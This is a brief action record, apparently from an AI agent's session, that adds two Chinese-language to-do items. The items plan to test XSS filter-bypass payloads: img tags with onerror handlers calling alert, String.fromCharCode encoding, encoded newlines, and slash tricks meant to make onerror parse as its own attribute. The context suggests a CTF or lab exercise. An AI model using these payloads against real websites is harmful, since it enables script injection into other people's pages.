# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"add":[{"id":"e8","text":"验证单引号变体：\u003cimg/src=x/onerror=alert(/XSS/)//%0A 与 \u003cimg/src=x/onerror=alert(String.fromCharCode(88,83,83))//%0A，找含 XSS 且能保留 onerror 属性语义的写法"},{"id":"e9","text":"验证 // 放在属性前而非值中：\u003cimg/src=x///onerror=alert('XSS')\u003e 与 \u003cimg/src=x//onerror=alert('XSS')\u003e%0A 类变体能否让 onerror 成为独立属性"}],"current":"e8"}}
```

